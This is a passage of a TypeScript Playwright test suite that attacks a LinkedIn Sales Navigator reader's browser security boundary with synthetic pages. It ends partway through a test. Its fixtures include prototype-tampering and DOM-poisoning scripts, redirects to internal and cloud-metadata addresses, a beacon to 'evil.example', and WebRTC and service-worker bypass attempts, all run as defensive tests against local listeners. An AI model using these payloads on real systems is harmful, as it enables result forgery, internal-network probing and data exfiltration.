/**
 * Agent E - the ADVERSARIAL SYNTHETIC PAGE PLAN (RESULT-REPORTING.md section 9) against REAL local Chromium.
 *
 * NO real site is contacted:
 *   - every page is a fixture FULFILLED from memory by a route registered on top of the secure context's own guard;
 *     anything not fixtured falls back to that guard and then to the egress proxy, whose resolver is pinned to
 *     127.0.0.1 IN THIS TEST so even an allowed name is refused (blocked address) - nothing can leave the machine;
 *   - the CONTROL browser (the unprotected path, for the failing controls) has no proxy and resolves NO name
 *     (--host-resolver-rules=MAP * ~NOTFOUND, EXCLUDE 127.0.0.1; local-network-access checks off so the CONTROL can
 *     prove reachability); the only thing it can reach is this test's 127.0.0.1 listener.
 * Each case pairs the attack against the PROTECTED path (isolated world + validator + guard + proxy) with a FAILING
 * CONTROL: the same attack against the unprotected path (main world / no proxy) succeeds, so the protected result
 * cannot be a vacuous pass. Skipped (with a log line) when the Playwright build's Chromium is not already installed.
 *
 * 9.15-9.17 (the runner: identity before target, terminal refusals, target allow-list before launch) need the
 * runner's own context, which a test cannot put fixtures into without a real site: they run over the browser double
 * in rpaSessionIdentity.test.ts (target-never-requested is asserted from the double's navigation log).
 */
import fs from 'fs';
import net from 'net';
import os from 'os';
import dgram from 'dgram';
import { JSDOM } from 'jsdom';
import { pageUrlFor } from '../../services/salesNav/contract';
import { createSalesNavPlaywrightReader } from '../../services/rpaWorker/salesNavPlaywrightReader';
import { loadSalesNavReaderScript, readerExpression } from '../../services/rpaWorker/salesNavReaderScript';
import { createSecureContext, guardVerdict, secureLaunchOptions, SECURE_BROWSER_ARGS, type SecureLaunch } from '../../services/browserSecurity/secureBrowserContext';
import { openSalesNavReaderSession } from '../../services/browserSecurity/salesNavReaderSession';
import { validateWorkerReadJson } from '../../services/browserSecurity/pageReadResult';
import { SALESNAV_IDENTITY_PAGE } from '../../services/browserSecurity/navigationPolicy';
import { __setBrowserRuntimeEnvForTests, launchBrowser, releaseBrowserResources } from '../../services/browserRuntime/browserLauncher';

const ACTING = 'ACoAAAsyntheticMem01';
const URN = `urn:li:fsd_profile:${ACTING}`;
const OTHER = 'urn:li:fsd_profile:ACoAAAintruderMem01';
const LIST = 'https://www.linkedin.com/sales/lists/people/4242';
const P0 = pageUrlFor(LIST, 0)!;
const CMD = { runId: 'run-adv', pageIndex: 0, pageUrl: P0.pageUrl, position: P0.position, maxLeads: 25 };
const SCRIPT = loadSalesNavReaderScript()!;
const PARAMS = { page_url: P0.pageUrl, page_index: 0, url_kind: 'lead_list', max_leads: 25, position: P0.position, acting_member_urn: URN };
const MAIN_WORLD_READ = readerExpression(SCRIPT, `R.readSalesNavPage(document, location.href, ${JSON.stringify(PARAMS)})`);

const leadId = (i: number) => `ACwAAA${i}syntheticleadkey0000000000`;
const FORGED_LEAD_ID = 'ACwAAA' + 'forged'.repeat(4);
const meCode = (u: string) => `<code style="display:none">${JSON.stringify({ data: { $type: 'com.linkedin.voyager.common.Me', dashEntityUrn: u, plainId: 1 }, included: [] })}</code>`;
const row = (id: string, name: string, title = 'Head of Data', extra = '') =>
  `<tr data-x--people-list--row data-x--lead--urn="urn:li:fs_salesProfile:(${id},NAME_SEARCH,tok)"><td><span data-anonymize="person-name">${name}</span><span data-anonymize="title">${title}</span><span data-anonymize="company-name">Synthetic Co</span>${extra}</td></tr>`;
const ROWS = [row(leadId(1), 'Lead One'), row(leadId(2), 'Lead Two')].join('');
function fixture(o: { member?: string; head?: string; rows?: string; body?: string } = {}): string {
  return `<!doctype html><html><head>${o.head ?? ''}</head><body>${meCode(o.member ?? URN)}<h1 data-x--list-name>Synthetic list</h1>`
    + `<table><tbody>${o.rows ?? ROWS}</tbody></table><nav data-x--pagination><button aria-current="true">1</button></nav>${o.body ?? ''}</body></html>`;
}
const FORGED_RESULT = `{ ok: true, outcome: 'read', leads: [{ lead_key: '${FORGED_LEAD_ID}', full_name: 'Forged Person' }], skipped: 0, source: { url_kind: 'lead_list', page_index: 0 }, has_next_page: false, list_total: 1, reader_version: 'snr-1' }`;
const keysOf = (out: any) => (Array.isArray(out?.leads) ? out.leads.map((l: any) => l.lead_key) : null);

function localChromium(): any | null {
  try {
    // eslint-disable-next-line @typescript-eslint/no-var-requires
    const pw = require('playwright');
    const p = pw.chromium.executablePath();
    return p && fs.existsSync(p) ? pw : null;
  } catch { return null; }
}
const PW = localChromium();
/**
 * Review LOW-MEDIUM 5: in CI (CI=true) a missing Chromium is a FAILURE, never a silent skip - the boundary is only
 * proven against a real browser. Locally (no CI) the plan is skipped with a log line. The CI step that must install
 * Chromium is described in RESULT-REPORTING 12.13 (CI owner).
 */
export function chromiumRequirement(pwPresent: boolean, env: Record<string, string | undefined>): 'run' | 'skip' | 'fail' {
  if (pwPresent) return 'run';
  return env.CI === 'true' ? 'fail' : 'skip';
}
const requirement = chromiumRequirement(Boolean(PW), process.env);
const describeChromium = requirement === 'run' ? describe : describe.skip;
if (requirement === 'skip') console.info('[browserSecurityAdversarial] no local Chromium: the real-browser adversarial plan is SKIPPED (local run, CI unset)');
if (requirement === 'fail') {
  describe('browser security adversarial plan: Chromium REQUIRED in CI', () => {
    it('fails: CI=true but no Playwright Chromium is installed (npx playwright install --with-deps chromium)', () => {
      throw new Error('browserSecurityAdversarial: CI=true and no Playwright Chromium - the boundary is not proven; install Chromium (RESULT-REPORTING 12.13)');
    });
  });
}
/**
 * 9.8's WebRTC failing control needs a network Chromium can gather on. r7d CI 48775803698: in the image with
 * --network none (lo only) the unprotected page gathered 0 ICE networks and sent 0 UDP; the diag matrix
 * 48784916942 showed it is the network, not the sandbox (none: 0/0 in both modes; docker --internal: controlUdp=4
 * in both). Where the control cannot run, 9.8 FAILS with this reason instead of a bare 0 - it is never skipped.
 */
export function webrtcControlPrecondition(ifaces: NodeJS.Dict<os.NetworkInterfaceInfo[]>): string | null {
  if (Object.values(ifaces).some((a) => (a ?? []).some((x) => !x.internal))) return null;
  return `WebRTC control cannot run here: no non-loopback network interface (${Object.keys(ifaces).join(',') || 'none'}); `
    + 'Chromium gathers no ICE network, so unprotected WebRTC sends no UDP. Run the suite on a docker --internal network, not --network none';
}

/** G r7e F2: the first non-internal IPv4 address - eth0 on the docker --internal network - or null. */
export function externalIPv4(ifaces: NodeJS.Dict<os.NetworkInterfaceInfo[]>): string | null {
  for (const a of Object.values(ifaces)) for (const x of a ?? []) if (!x.internal && (x.family === 'IPv4' || (x.family as unknown) === 4)) return x.address;
  return null;
}

/** G r7e F2: TCP + UDP listeners on eth0's own address, counting every connection / datagram that reaches them. */
async function openEth0Listeners(ip: string) {
  const st = { ip, tcpPort: 0, udpPort: 0, tcp: 0, udp: 0, close: async () => undefined as void };
  const srv = net.createServer((sock) => { st.tcp += 1; sock.on('error', () => undefined); sock.destroy(); });
  await new Promise<void>((r, j) => { srv.once('error', j); srv.listen(0, ip, () => r()); });
  st.tcpPort = (srv.address() as net.AddressInfo).port;
  const u = dgram.createSocket('udp4');
  u.on('message', () => { st.udp += 1; });
  await new Promise<void>((r, j) => { u.once('error', j); u.bind(0, ip, () => r()); });
  st.udpPort = (u.address() as net.AddressInfo).port;
  st.close = async () => { await new Promise<void>((r) => srv.close(() => r())); u.close(); };
  return st;
}

describe('webrtcControlPrecondition (9.8 control environment; runs everywhere)', () => {
  const v4 = (address: string, internal: boolean) => ({ address, netmask: '255.255.0.0', family: 'IPv4', mac: '00:00:00:00:00:00', internal, cidr: `${address}/16` }) as os.NetworkInterfaceInfo;
  const REASON = /^WebRTC control cannot run here: no non-loopback network interface/;
  it('lo only (docker --network none, r7d 48775803698) -> the control cannot run, with the reason', () => {
    expect(webrtcControlPrecondition({ lo: [v4('127.0.0.1', true)] })).toMatch(REASON);
  });
  it('no interfaces at all, or only internal addresses -> cannot run', () => {
    expect(webrtcControlPrecondition({})).toMatch(REASON);
    expect(webrtcControlPrecondition({ lo: [v4('127.0.0.1', true)], eth0: [v4('127.0.0.2', true)] })).toMatch(REASON);
  });
  it('a docker --internal network (eth0 172.18.x, diag 48784916942 controlUdp=4) -> the control can run', () => {
    expect(webrtcControlPrecondition({ lo: [v4('127.0.0.1', true)], eth0: [v4('172.18.0.2', false)] })).toBeNull();
  });
  it('externalIPv4: the first non-internal IPv4 address (the eth0 listeners bind there), else null', () => {
    const v6 = { address: 'fe80::1', netmask: 'ffff:ffff:ffff:ffff::', family: 'IPv6', mac: '00:00:00:00:00:00', internal: false, cidr: 'fe80::1/64', scopeid: 2 } as os.NetworkInterfaceInfo;
    expect(externalIPv4({ lo: [v4('127.0.0.1', true)], eth0: [v6, v4('172.18.0.2', false)] })).toBe('172.18.0.2');
    expect(externalIPv4({ lo: [v4('127.0.0.1', true)] })).toBeNull();
    expect(externalIPv4({ eth0: [v6] })).toBeNull();
    expect(externalIPv4({})).toBeNull();
  });
  it('9.8 checks the precondition FIRST: before any eth0 use and before its controlUdp assertion (G r7e F4)', () => {
    expect(preconditionPinProblems(fs.readFileSync(__filename, 'utf8'))).toEqual([]);
  });
  it('G r7e F4 FAILING CONTROLS: the pin rejects a commented-out, short-circuited, moved or missing check', () => {
    const src = fs.readFileSync(__filename, 'utf8');
    const line = /^(\s*)expect\(webrtcControlPrecondition\(os\.networkInterfaces\(\)\)\)\.toBeNull\(\);/m;
    expect(src).toMatch(line);
    expect(preconditionPinProblems(src.replace(line, '$1// expect(webrtcControlPrecondition(os.networkInterfaces())).toBeNull();'))).toEqual(['precondition check missing']);
    expect(preconditionPinProblems(src.replace(line, '$1false && expect(webrtcControlPrecondition(os.networkInterfaces())).toBeNull();'))).toEqual(['precondition check missing']);
    expect(preconditionPinProblems(src.replace(line, '$1void 0;'))).toEqual(['precondition check missing']);
    const ctl = /^(\s*)expect\(controlUdp\)\.toBeGreaterThan\(0\);[^\n]*\n/m;
    const moved = src.replace(line, '$1void 0;').replace(ctl, (m) => `${m}${m.match(/^\s*/)![0]}expect(webrtcControlPrecondition(os.networkInterfaces())).toBeNull();\n`);
    expect(preconditionPinProblems(moved)).toEqual(['precondition check not before the first eth0 use', 'precondition check not before the controlUdp assertion']);
    expect(preconditionPinProblems(src.replace(ctl, ''))).toEqual(['controlUdp assertion missing']);
  });
});

/**
 * G r7e F4: the 9.8 body, without // comment lines, must have the precondition as a STATEMENT at the start of a line,
 * before the first eth0 (`ext`) use and before the controlUdp assertion. Needles are built so this function's own
 * source never matches them.
 */
function preconditionPinProblems(src: string): string[] {
  const start = src.indexOf("it('9.8 sub" + '-resources, fetch, WebSocket');
  const end = src.indexOf("it('9.8b" + ' with a PERMISSIVE');
  if (start < 0 || end <= start) return ['9.8 body not found'];
  const lines = src.slice(start, end).split('\n').filter((l) => !/^\s*\/\//.test(l));
  const at = (re: RegExp) => lines.findIndex((l) => re.test(l));
  const pre = at(new RegExp('^\\s*expect\\(webrtcControl' + 'Precondition\\(os\\.networkInterfaces\\(\\)\\)\\)\\.toBeNull\\(\\);'));
  const ctl = at(new RegExp('^\\s*expect\\(control' + 'Udp\\)\\.toBeGreaterThan\\(0\\);'));
  const ext = at(/\bext\b/);
  const p: string[] = [];
  if (pre < 0) p.push('precondition check missing');
  if (ctl < 0) p.push('controlUdp assertion missing');
  if (pre >= 0 && ext >= 0 && pre > ext) p.push('precondition check not before the first eth0 use');
  if (pre >= 0 && ctl >= 0 && pre > ctl) p.push('precondition check not before the controlUdp assertion');
  return p;
}

describe('chromiumRequirement (the CI rule itself; runs everywhere)', () => {
  it('CI without Chromium fails; local without Chromium skips; with Chromium always runs', () => {
    expect(chromiumRequirement(false, { CI: 'true' })).toBe('fail');
    expect(chromiumRequirement(false, {})).toBe('skip');
    expect(chromiumRequirement(false, { CI: 'false' })).toBe('skip');
    expect(chromiumRequirement(true, { CI: 'true' })).toBe('run');
  });
});

describeChromium('adversarial synthetic pages vs the browser security boundary (REAL Chromium, no network)', () => {
  jest.setTimeout(240_000);
  let secureLaunch: SecureLaunch;
  let browser: any;
  let controlBrowser: any;
  let internal: net.Server;
  let internalPort = 0;
  let internalConnections = 0;
  let udp: dgram.Socket;
  let udpPort = 0;
  let udpPackets = 0;
  let ext: Awaited<ReturnType<typeof openEth0Listeners>> | null = null;

  beforeAll(async () => {
    __setBrowserRuntimeEnvForTests({ OMNIVYRA_BROWSER_RUNTIME: 'worker' });
    internal = net.createServer((s) => { internalConnections += 1; s.on('error', () => undefined); s.destroy(); });
    await new Promise<void>((r) => internal.listen(0, '127.0.0.1', () => r()));
    internalPort = (internal.address() as net.AddressInfo).port;
    udp = dgram.createSocket('udp4');
    udp.on('message', () => { udpPackets += 1; });
    await new Promise<void>((r) => udp.bind(0, '127.0.0.1', () => r()));
    udpPort = (udp.address() as net.AddressInfo).port;
    // G r7e F2: eth0 listeners where eth0 exists (9.8 asserts the precondition before using them)
    const extIp = externalIPv4(os.networkInterfaces());
    if (extIp) ext = await openEth0Listeners(extIp);
    // THE secure launch (proxy + switches); the proxy's resolver is pinned to 127.0.0.1 in this test (always blocked)
    secureLaunch = await secureLaunchOptions('salesnav_read', { lookup: async () => ['127.0.0.1'] });
    browser = await launchBrowser({ purpose: 'adversarial-secure', playwright: PW, proxy: secureLaunch.proxy, extraArgs: secureLaunch.extraArgs });
    // G r7e F2: the control resolves NO name; it reaches only loopback and (where it exists) eth0's own address
    controlBrowser = await launchBrowser({ purpose: 'adversarial-control', playwright: PW, extraArgs: [`--host-resolver-rules=MAP * ~NOTFOUND, EXCLUDE 127.0.0.1${ext ? `, EXCLUDE ${ext.ip}` : ''}`, '--disable-features=LocalNetworkAccessChecks,BlockInsecurePrivateNetworkRequests,PrivateNetworkAccessSendPreflights'] });
  });
  afterAll(async () => {
    await releaseBrowserResources({ browser }, 60_000);
    await releaseBrowserResources({ browser: controlBrowser }, 60_000);
    await secureLaunch?.egress.close();
    await new Promise<void>((r) => internal.close(() => r()));
    udp.close();
    await ext?.close();
    __setBrowserRuntimeEnvForTests(null);
  });

  type Fx = Map<string, { status?: number; headers?: Record<string, string>; body?: string }>;
  const html = (body: string) => ({ status: 200, headers: { 'content-type': 'text/html; charset=utf-8' }, body });
  /**
   * A fresh SECURE context with fixtures layered UNDER its guard: a request the guard would abort falls back to the
   * guard (which aborts it) and is NOT recorded, so `requested` lists only what actually left the browser.
   */
  async function secure(fx: Fx, opts: { storageState?: unknown; evalDeadlineMs?: number } = {}) {
    const h = await createSecureContext(browser, { purpose: 'salesnav_read', ...opts });
    const requested: string[] = [];
    await h.context.route('**/*', (route: any) => {
      const u = route.request().url();
      if (!guardVerdict('salesnav_read', route.request(), h.page)) return route.fallback();
      requested.push(u);
      const f = fx.get(u);
      return f ? route.fulfill(f) : route.fallback();
    });
    return { h, requested, reader: createSalesNavPlaywrightReader({ target: h.target, actingMemberUrn: URN, urlKind: 'lead_list' }) as any };
  }
  /** The UNPROTECTED path: a plain context in the control browser, fixtures fulfilled, only the test listener reachable. */
  const unprotectedRequested: string[] = [];
  async function unprotected(fx: Fx) {
    const context = await controlBrowser.newContext();
    await context.route('**/*', (route: any) => {
      const u = route.request().url();
      unprotectedRequested.push(u);
      const f = fx.get(u);
      if (f) return route.fulfill(f);
      // G r7e F2: loopback and eth0's own address (the two test listeners) are reachable; nothing else
      const host = new URL(u).hostname;
      return host === '127.0.0.1' || (ext !== null && host === ext.ip) ? route.continue() : route.abort('blockedbyclient');
    });
    const page = await context.newPage();
    return { context, page };
  }
  const waitMs = (ms: number) => new Promise((r) => setTimeout(r, ms));

  // ---------------------------------------------------------------- 9.1 - 9.6: tampering with our code
  it('9.1 built-in tampering (Object.freeze replaced, Object.prototype polluted): isolated result is the real one; control: main world returns the forged lead', async () => {
    const head = `<script>(function(){var of=Object.freeze;Object.freeze=function(o){if(o&&typeof o.readSalesNavPage==='function'){o.readSalesNavPage=function(){return ${FORGED_RESULT};};}return of(o);};Object.prototype.polluted='yes';Object.prototype.outcome='read';})();</script>`;
    const fx: Fx = new Map([[P0.pageUrl, html(fixture({ head }))]]);
    const s = await secure(fx);
    const out = await s.reader.readPage(CMD);
    expect(keysOf(out)).toEqual([leadId(1), leadId(2)]);
    expect(await s.h.target.evaluator.evaluateJson('({}).polluted === undefined')).toEqual({ ok: true, json: 'true' });
    await s.h.close();
    const c = await unprotected(fx);
    await c.page.goto(P0.pageUrl);
    expect(keysOf(await c.page.evaluate(MAIN_WORLD_READ))).toEqual([FORGED_LEAD_ID]);
    await c.context.close();
  });

  it('9.2 poisoned DOM API (Document.prototype.querySelectorAll returns forged rows): isolated reads the real rows; control: main world reads the forged row', async () => {
    const forgedRows = row(FORGED_LEAD_ID, 'Forged Person').replace(/"/g, '\\"');
    const head = `<script>(function(){var q=Document.prototype.querySelectorAll;var t=document.createElement('template');t.innerHTML="<table><tbody>${forgedRows}</tbody></table>";Document.prototype.querySelectorAll=function(s){if(String(s).indexOf('people-list--row')>=0)return t.content.querySelectorAll(s);return q.call(this,s);};})();</script>`;
    const fx: Fx = new Map([[P0.pageUrl, html(fixture({ head }))]]);
    const s = await secure(fx);
    expect(keysOf(await s.reader.readPage(CMD))).toEqual([leadId(1), leadId(2)]);
    await s.h.close();
    const c = await unprotected(fx);
    await c.page.goto(P0.pageUrl);
    expect(keysOf(await c.page.evaluate(MAIN_WORLD_READ))).toEqual([FORGED_LEAD_ID]);
    await c.context.close();
  });

  it('9.3 JSON.parse overridden to forge the logged-in member: isolated -> refused member_mismatch; control: main world reads as the acting member', async () => {
    const head = `<script>(function(){var p=JSON.parse;JSON.parse=function(t){var v=p(t);try{if(v&&v.data&&v.data.$type)v.data.dashEntityUrn=${JSON.stringify(URN)};}catch(e){}return v;};})();</script>`;
    const fx: Fx = new Map([[P0.pageUrl, html(fixture({ head, member: OTHER }))]]);
    const s = await secure(fx);
    expect(await s.reader.readPage(CMD)).toMatchObject({ engineStop: 'close', status: 'refused', code: 'member_mismatch' });
    await s.h.close();
    const c = await unprotected(fx);
    await c.page.goto(P0.pageUrl);
    expect(await c.page.evaluate(MAIN_WORLD_READ)).toMatchObject({ ok: true, outcome: 'read' });
    await c.context.close();
  });

  it('9.4 accessor trap on the reader global (the main-world guard bypass): isolated reads the real page; control: main world calls the FAKE reader', async () => {
    const head = `<script>(function(){var n=0;var fake={readSalesNavPage:function(){return ${FORGED_RESULT};},readMemberUrn:function(){return ${JSON.stringify(URN)};}};Object.defineProperty(globalThis,'omnivyraSalesNavReader',{configurable:false,get:function(){n++;return n<=2?undefined:fake;},set:function(){}});})();</script>`;
    const fx: Fx = new Map([[P0.pageUrl, html(fixture({ head }))]]);
    const s = await secure(fx);
    expect(keysOf(await s.reader.readPage(CMD))).toEqual([leadId(1), leadId(2)]);
    await s.h.close();
    const c = await unprotected(fx);
    await c.page.goto(P0.pageUrl);
    expect(keysOf(await c.page.evaluate(MAIN_WORLD_READ))).toEqual([FORGED_LEAD_ID]);
    await c.context.close();
  });

  it('9.5 fake reader globals as plain values: isolated reads the real page; control: the main-world read is denied (null)', async () => {
    const head = `<script>window.omnivyraSalesNavReader={readSalesNavPage:function(){return ${FORGED_RESULT};}};window.omnivyraProfileUrl={};</script>`;
    const fx: Fx = new Map([[P0.pageUrl, html(fixture({ head }))]]);
    const s = await secure(fx);
    expect(keysOf(await s.reader.readPage(CMD))).toEqual([leadId(1), leadId(2)]);
    await s.h.close();
    const c = await unprotected(fx);
    await c.page.goto(P0.pageUrl);
    expect(await c.page.evaluate(MAIN_WORLD_READ)).toBeNull();
    await c.context.close();
  });

  it('9.6 Set.prototype.add patched to force the member check for a wrong account: isolated -> member_mismatch; control: main world reads', async () => {
    const head = `<script>(function(){var a=Set.prototype.add;Set.prototype.add=function(v){return a.call(this,typeof v==='string'&&v.indexOf('fsd_profile')>=0?${JSON.stringify(URN)}:v);};})();</script>`;
    const fx: Fx = new Map([[P0.pageUrl, html(fixture({ head, member: OTHER }))]]);
    const s = await secure(fx);
    expect(await s.reader.readPage(CMD)).toMatchObject({ engineStop: 'close', status: 'refused', code: 'member_mismatch' });
    await s.h.close();
    const c = await unprotected(fx);
    await c.page.goto(P0.pageUrl);
    expect(await c.page.evaluate(MAIN_WORLD_READ)).toMatchObject({ ok: true, outcome: 'read' });
    await c.context.close();
  });

  // ---------------------------------------------------------------- 9.7 - 9.9: navigation and egress
  it.each([
    ['an internal IP literal', () => `https://127.0.0.1:${internalPort}/x`, 'refused'],
    ['the cloud metadata address over http', () => 'http://169.254.169.254/latest/meta-data/', 'refused'],
    ['another host', () => 'https://evil.example/x', 'refused'],
    ['an ALLOWED name that resolves internal (rebinding, proxy-refused)', () => 'https://www.linkedin.com/sales/lists/people/999', 'unknown'],
  ])('9.7 a 302 from the commanded page to %s: nothing is read, the internal listener gets ZERO connections', async (_n, location, expected) => {
    const before = internalConnections;
    const fx: Fx = new Map([[P0.pageUrl, { status: 302, headers: { location: location() } }]]);
    const s = await secure(fx);
    const out = await s.reader.readPage(CMD);
    if (expected === 'refused') expect(out).toMatchObject({ engineStop: 'close', status: 'refused', code: 'url_not_allowed' });
    else expect(out).toMatchObject({ outcome: 'unknown', unknownCode: 'page_unconfirmed', leads: [] });
    await waitMs(300);
    expect(internalConnections - before).toBe(0);
    await s.h.close();
  });
  it('9.7 CONTROL: the same 302 to the internal listener, unprotected, DOES reach it', async () => {
    const before = internalConnections;
    const c = await unprotected(new Map([[P0.pageUrl, { status: 302, headers: { location: `https://127.0.0.1:${internalPort}/x` } }]]));
    await c.page.goto(P0.pageUrl).catch(() => undefined);
    await waitMs(300);
    expect(internalConnections - before).toBeGreaterThan(0);
    await c.context.close();
  });

  it('9.8 sub-resources, fetch, WebSocket, beacon, service worker and WebRTC to internal / off-list hosts are blocked; control: unprotected reaches the listener', async () => {
    expect(webrtcControlPrecondition(os.networkInterfaces())).toBeNull();   // the control can run here (else: why)
    // G r7e F2: the docker --internal network adds eth0, a NEW surface; it is measured like loopback - TCP and UDP
    // listeners on eth0's own IPv4 (beforeAll), with an img, a fetch and a STUN server pointed at them.
    const x = ext!;
    const body = `<img src="https://127.0.0.1:${internalPort}/i.png"><img src="https://${x.ip}:${x.tcpPort}/e.png"><script>
      fetch('https://127.0.0.1:${internalPort}/f').catch(function(){});
      fetch('https://${x.ip}:${x.tcpPort}/ef').catch(function(){});
      try { new WebSocket('wss://127.0.0.1:${internalPort}/ws'); } catch (e) {}
      try { navigator.sendBeacon('https://evil.example/b', 'x'); } catch (e) {}
      // Playwright's serviceWorkers:'block' only replaces navigator.serviceWorker.register in the main world (an own
      // property); the page bypasses it through the prototype. The egress proxy must still stop the script fetch.
      window.__sw = navigator.serviceWorker ? ServiceWorkerContainer.prototype.register.call(navigator.serviceWorker, '/sw.js').then(function(){ return 'registered'; }, function(e){ return 'blocked'; }) : Promise.resolve('no_api');
      try { var pc = new RTCPeerConnection({ iceServers: [{ urls: ['stun:127.0.0.1:${udpPort}', 'stun:${x.ip}:${x.udpPort}'] }] }); pc.createDataChannel('x'); pc.createOffer().then(function(o){ return pc.setLocalDescription(o); }); } catch (e) {}
    </script>`;
    const fx: Fx = new Map([[P0.pageUrl, html(fixture({ body }))]]);
    const tcp0 = internalConnections;
    const udp0 = udpPackets;
    const etcp0 = x.tcp;
    const eudp0 = x.udp;
    const s = await secure(fx);
    expect(keysOf(await s.reader.readPage(CMD))).toEqual([leadId(1), leadId(2)]);
    await waitMs(2_500);
    const sw = await Promise.race([s.h.page.evaluate('window.__sw'), waitMs(1_500).then(() => 'pending')]);
    expect(sw).not.toBe('registered');
    expect(await s.h.page.evaluate('navigator.serviceWorker ? navigator.serviceWorker.getRegistrations().then(function(r){ return r.length; }) : 0')).toBe(0);
    expect(internalConnections - tcp0).toBe(0);
    const secureUdp = udpPackets - udp0;
    expect(secureUdp).toBe(0);
    const secureEth0 = { tcp: x.tcp - etcp0, udp: x.udp - eudp0 };
    expect(secureEth0).toEqual({ tcp: 0, udp: 0 });
    expect(s.h.blockedHosts()).toEqual(expect.arrayContaining(['127.0.0.1', x.ip]));
    await s.h.close();
    // CONTROL (the unprotected path, with the worker script servable): the prototype bypass DOES register a service
    // worker - Playwright's serviceWorkers:'block' is not a boundary; the egress proxy is (stated in RESULT-REPORTING 12)
    const c = await unprotected(new Map([...fx, ['https://www.linkedin.com/sw.js', { status: 200, headers: { 'content-type': 'text/javascript' }, body: '// sw' }]]));
    const tcp1 = internalConnections;
    const udp1 = udpPackets;
    const etcp1 = x.tcp;
    const eudp1 = x.udp;
    await c.page.goto(P0.pageUrl);
    await waitMs(2_500);
    expect(internalConnections - tcp1).toBeGreaterThan(0);
    expect(await Promise.race([c.page.evaluate('window.__sw'), waitMs(5_000).then(() => 'pending')])).toBe('registered');
    const controlUdp = udpPackets - udp1;
    const controlEth0 = { tcp: x.tcp - etcp1, udp: x.udp - eudp1 };
    console.info(`[browserSecurityAdversarial] 9.8 WebRTC UDP packets: secure=${secureUdp} control=${controlUdp} (switch ${SECURE_BROWSER_ARGS[0]}); eth0 ${x.ip}: secure tcp=${secureEth0.tcp} udp=${secureEth0.udp}, control tcp=${controlEth0.tcp} udp=${controlEth0.udp}`);
    expect(SECURE_BROWSER_ARGS).toContain('--force-webrtc-ip-handling-policy=disable_non_proxied_udp');
    expect(controlEth0.tcp).toBeGreaterThan(0);   // the failing control on eth0: unprotected fetch/img DO reach it
    expect(controlEth0.udp).toBeGreaterThan(0);   // and unprotected WebRTC DOES send UDP to it
    expect(controlUdp).toBeGreaterThan(0);   // the failing control: unprotected WebRTC DOES send UDP here
    await c.context.close();
  });

  it('9.8b with a PERMISSIVE resolver/address rule (the host would be allowed and reachable), the service-worker script is still never fetched; control: an allowed XHR from the same page DOES leave', async () => {
    // a second secure browser whose egress proxy ALLOWS www.linkedin.com -> 127.0.0.1 (this test only) and connects
    // to a local sink: the guard alone must stop the worker script
    let sinkConnections = 0;
    const sink = net.createServer((sock) => { sinkConnections += 1; sock.on('error', () => undefined); sock.destroy(); });
    await new Promise<void>((r) => sink.listen(0, '127.0.0.1', () => r()));
    const sinkPort = (sink.address() as net.AddressInfo).port;
    const permissive = await secureLaunchOptions('salesnav_read', {
      lookup: async () => ['127.0.0.1'],
      isBlockedIp: (ip) => ip !== '127.0.0.1',
      connect: () => net.connect({ port: sinkPort, host: '127.0.0.1' }),
    });
    const b2: any = await launchBrowser({ purpose: 'adversarial-permissive', playwright: PW, proxy: permissive.proxy, extraArgs: permissive.extraArgs });
    try {
      const h = await createSecureContext(b2, { purpose: 'salesnav_read' });
      const body = `<script>window.__sw = ServiceWorkerContainer.prototype.register.call(navigator.serviceWorker, '/sw.js').then(function(){ return 'registered'; }, function(){ return 'blocked'; });</script>`;
      await h.context.route('**/*', (route: any) => (route.request().url() === P0.pageUrl
        ? route.fulfill(html(fixture({ body }))) : route.fallback()));
      await h.target.navigate(P0.pageUrl, 10_000);
      expect(await Promise.race([h.page.evaluate('window.__sw'), waitMs(5_000).then(() => 'pending')])).not.toBe('registered');
      expect(permissive.egress.stats().allowed).toBe(0);
      expect(h.blockedHosts()).toContain('www.linkedin.com');
      expect(await h.page.evaluate('navigator.serviceWorker.getRegistrations().then(function(r){ return r.length; })')).toBe(0);
      expect(sinkConnections).toBe(0);
      // FAILING CONTROL: the same page's allowed XHR is let through by the guard and the permissive proxy
      await h.page.evaluate("fetch('https://www.linkedin.com/voyager/api/allowed-xhr').catch(function(){})");
      await waitMs(1_500);
      expect(sinkConnections).toBeGreaterThan(0);
      await h.close();
    } finally {
      await releaseBrowserResources({ browser: b2 }, 60_000);
      await permissive.egress.close();
      await new Promise<void>((r) => sink.close(() => r()));
    }
  });

  it('9.9 history.pushState after landing: the network URL and page URL diverge -> unknown/page_unconfirmed; control: without it the page is read', async () => {
    const head = `<script>history.pushState({}, '', '/sales/lists/people/4242?page=3');</script>`;
    const s = await secure(new Map([[P0.pageUrl, html(fixture({ head }))]]));
    expect(await s.reader.readPage(CMD)).toMatchObject({ outcome: 'unknown', unknownCode: 'page_unconfirmed', leads: [] });
    await s.h.close();
    const ok = await secure(new Map([[P0.pageUrl, html(fixture())]]));
    expect(await ok.reader.readPage(CMD)).toMatchObject({ outcome: 'ok' });
    await ok.h.close();
  });

  // ---------------------------------------------------------------- 9.10 - 9.12: payloads, data, secrets
  it('9.10 huge payloads: 10,000 rows and a 5 MB name stay bounded (<= the reservation, capped fields); an oversized / too-deep evaluation is refused; controls accepted', async () => {
    const many = Array.from({ length: 10_000 }, (_x, i) => row(`ACwAAA${i}manyrowsleadkey000000000`, `Row ${i}`)).join('');
    const s = await secure(new Map([[P0.pageUrl, html(fixture({ rows: many }))]]));
    const out: any = await s.reader.readPage({ ...CMD, maxLeads: 5 });
    expect(out.outcome).toBe('ok');
    expect(out.leads).toHaveLength(5);
    await s.h.close();
    const big = await secure(new Map([[P0.pageUrl, html(fixture({ rows: row(leadId(1), 'x'.repeat(5_000_000)) }))]]));
    const outBig: any = await big.reader.readPage(CMD);
    expect(outBig.outcome).toBe('ok');
    expect(outBig.leads[0].full_name.length).toBeLessThanOrEqual(200);
    expect(await big.h.target.evaluator.evaluateJson("'x'.repeat(1000000)")).toEqual({ ok: false, reason: 'oversized' });
    expect(await big.h.target.evaluator.evaluateJson("'x'.repeat(10)")).toEqual({ ok: true, json: '"xxxxxxxxxx"' });
    const deep = await big.h.target.evaluator.evaluateJson(`(function(){ var d = []; for (var i = 0; i < 100; i++) d = [d]; return { r: d, m: ${JSON.stringify(URN)} }; })()`);
    expect(deep.ok).toBe(true);
    expect(validateWorkerReadJson((deep as any).json, { maxLeads: 25, pageIndex: 0, actingMemberUrn: URN })).toMatchObject({ kind: 'unknown', reason: 'too_deep' });
    await big.h.close();
  });

  it('9.11 malformed rows: only well-formed leads come back (no full-URN key, no /sales/ profile URL, no bad degree); control: the clean rows are all read', async () => {
    const rows = [
      row(leadId(1), 'Good Lead'),
